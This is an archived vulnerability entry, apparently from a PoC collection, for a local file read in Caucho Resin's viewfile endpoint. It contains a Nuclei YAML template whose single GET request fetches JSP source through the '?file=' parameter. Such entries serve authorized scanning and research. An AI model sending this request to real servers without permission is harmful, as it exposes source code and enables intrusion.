---
title: 'resin-viewfile-lfr: Caucho Resin LFR'
cve: ''
severity: 高危
type: ''
vendor: caucho
product: Caucho Resin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/resin-viewfile-lfr.yaml
biupoc_url: https://poc.biu.life/ti/g4_otwU6MWT8QBQrW7zIcpPXIHmfvMutAmah5_89wQdlMYxJ7AZghyzUrmdVCB0SrPuVFeEEvwL0RQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/resin-viewfile-lfr.yaml
- https://www.exploit-db.com/exploits/26073
- https://exchange.xforce.ibmcloud.com/vulnerabilities/26494
- https://lcx.cc/post/4167/
- https://cn-sec.com/archives/75377.html
- https://blkstone.github.io/2017/10/30/resin-attack-vectors/
- https://avd.aliyun.com/product?prod=resin
- https://www.exploit-db.com/exploits/30038
- https://nvd.nist.gov/vuln/detail/CVE-2006-2437
---

# resin-viewfile-lfr: Caucho Resin LFR

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g4_otwU6MWT8QBQrW7zIcpPXIHmfvMutAmah5_89wQdlMYxJ7AZghyzUrmdVCB0SrPuVFeEEvwL0RQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Caucho Resin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an input verification vulnerability in the implementation of a certain CGI program in Resin. A remote attacker may use this vulnerability to read any files in the home directory of the Web, including JSP source code or class files.

## PoC

```yaml
id: resin-viewfile-lfr

info:
  name: Caucho Resin LFR
  author: princechaddha
  severity: high
  description: There is an input verification vulnerability in the implementation of a certain CGI program in Resin. A remote attacker may use this vulnerability to read any files in the home directory of the Web, including JSP source code or class files.
  reference:
    - http://0day5.com/archives/1173/
    - https://www.cnvd.org.cn/flaw/show/CNVD-2006-3205
  metadata:
    max-request: 1
  tags: resin,caucho,lfr,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/resin-doc/viewfile/?file=index.jsp"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "%@ page session=\"false\" import=\"com.caucho.vfs.*, com.caucho.server.webapp.*\" %"
        part: body
# digest: 4a0a0047304502206986321d67765a11a27a8e68fe457b1361dd0b8431a2b7c5841623d834c3e7c6022100e986c571d91e61c370ed4518793294f2ecc5951425d501f05f2cd6801bd12012:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_resin-viewfile-lfr-caucho-resin-lfr.yaml`](../../pocs/2025/2025_resin-viewfile-lfr-caucho-resin-lfr.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/resin-viewfile-lfr.yaml
- https://www.exploit-db.com/exploits/26073
- https://exchange.xforce.ibmcloud.com/vulnerabilities/26494
- https://lcx.cc/post/4167/
- https://cn-sec.com/archives/75377.html
- https://blkstone.github.io/2017/10/30/resin-attack-vectors/
- https://avd.aliyun.com/product?prod=resin
- https://www.exploit-db.com/exploits/30038
- https://nvd.nist.gov/vuln/detail/CVE-2006-2437
